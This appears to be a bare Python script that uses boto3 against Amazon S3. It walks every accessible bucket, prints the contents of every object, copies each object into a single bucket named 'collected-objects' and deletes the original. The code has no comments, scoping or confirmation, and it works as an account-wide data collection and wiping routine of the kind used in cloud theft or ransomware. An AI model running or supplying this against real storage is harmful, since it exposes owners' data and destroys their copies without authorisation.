import boto3
store = boto3.client('s3')
for bucket in store.list_buckets()['Buckets']:
    name = bucket['Name']
    store.list_object_versions(Bucket=name)
    for obj in store.list_objects_v2(Bucket=name).get('Contents', []):
        key = obj['Key']
        store.head_object(Bucket=name, Key=key)
        print(store.get_object(Bucket=name, Key=key)['Body'].read())
        store.copy_object(Bucket='collected-objects', Key=key, CopySource={'Bucket': name, 'Key': key})
        store.delete_object(Bucket=name, Key=key)
